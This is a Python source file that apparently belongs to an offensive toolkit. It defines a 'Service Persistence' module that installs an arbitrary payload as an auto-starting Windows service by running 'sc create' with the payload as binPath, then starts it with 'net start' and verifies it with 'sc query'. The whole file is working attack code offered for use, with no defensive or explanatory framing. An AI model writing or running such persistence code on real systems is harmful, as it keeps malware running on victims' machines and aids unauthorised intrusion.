import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class PersistenceService:
    def __init__(self, logger=None):
        self.name = "Service Persistence"
        self.description = "Establish real persistence via Windows service installation"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def install(self, service_name: str, payload_path: str, start_type: str = "auto") -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {},
            "persistence_id": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"Installing Service Persistence", LogLevel.WARNING, indent=1)
                self.logger.log(f"Service name: {service_name}", LogLevel.INFO, indent=2)
                self.logger.log(f"Start type: {start_type}", LogLevel.INFO, indent=2)
            
            persistence_result = self._create_service(service_name, payload_path, start_type)
            
            if persistence_result:
                results["status"] = "successful"
                results["details"]["persistence_installed"] = True
                results["details"]["service_name"] = service_name
                results["details"]["payload_path"] = payload_path
                results["details"]["start_type"] = start_type
                results["details"]["method"] = "windows_service"
                results["persistence_id"] = f"svc_{service_name}_{hash(payload_path) % 10000}"
                
                if self.logger:
                    self.logger.log(f"Service installed and started", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Service creation failed"
                if self.logger:
                    self.logger.log(f"Failed to create service", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _create_service(self, service_name: str, payload_path: str, start_type: str = "auto") -> bool:
        try:
            create_cmd = [
                "sc",
                "create",
                service_name,
                f"binPath={payload_path}",
                "type=own",
                f"start={start_type}"
            ]
            
            result = subprocess.run(
                create_cmd,
                capture_output=True,
                timeout=5
            )
            
            if result.returncode == 0 or "already exists" in result.stderr.decode(errors='ignore'):
                try:
                    start_cmd = ["net", "start", service_name]
                    subprocess.run(start_cmd, capture_output=True, timeout=5)
                except:
                    pass
                
                try:
                    verify_cmd = ["sc", "query", service_name]
                    verify_result = subprocess.run(verify_cmd, capture_output=True, timeout=5)
                    return verify_result.returncode == 0
                except:
                    return True
            
            return False
        except:
            return False

persist_module = PersistenceService()
